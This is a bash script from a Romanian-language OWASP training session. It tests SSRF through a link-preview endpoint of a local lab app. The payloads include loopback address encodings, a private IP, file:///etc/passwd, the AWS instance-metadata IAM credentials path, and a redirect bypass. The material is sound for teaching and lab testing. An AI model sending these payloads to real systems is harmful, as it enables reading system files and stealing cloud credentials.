#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Sesiunea 7 · SSRF prin link preview: destinație externă, loopback în mai multe scrieri, rețea privată, file://, redirect
# ⚖️ Rulează DOAR pe laboratorul local FinPulse. BASE implicit: http://localhost:3000
set -u
BASE="${BASE:-http://localhost:3000}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "$HERE/../_lib.sh" ] && source "$HERE/../_lib.sh"
type login >/dev/null 2>&1 || login() { curl -s -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'; }
source "$HERE/tools/s7_lib.sh"
step() { printf 'qa@finpulse-lab:~$ %s\n' "$1"; eval "$1"; printf '\n'; }
type lab_reset >/dev/null 2>&1 && lab_reset
cd "$HERE"

step 'TOKEN=$(login alice@alpha.finpulse.test '\''Alpha#2026'\'')'
step 'preview '\''https://example.com/'\'''
step 'preview '\''http://127.0.0.1:3000/__lab/info'\'''
step 'preview '\''http://2130706433/__lab/info'\'''
step 'preview '\''http://[::ffff:127.0.0.1]/__lab/info'\'''
step 'preview '\''http://localtest.me/__lab/info'\'''
step 'preview '\''http://10.0.0.5/'\'''
step 'preview '\''file:///etc/passwd'\'''
step 'preview '\''http://169.254.169.254/latest/meta-data/iam/security-credentials/finpulse-ec2-role'\'''
step 'preview '\''https://redirect.example/redirect?to=http://169.254.169.254/latest/meta-data/'\'''
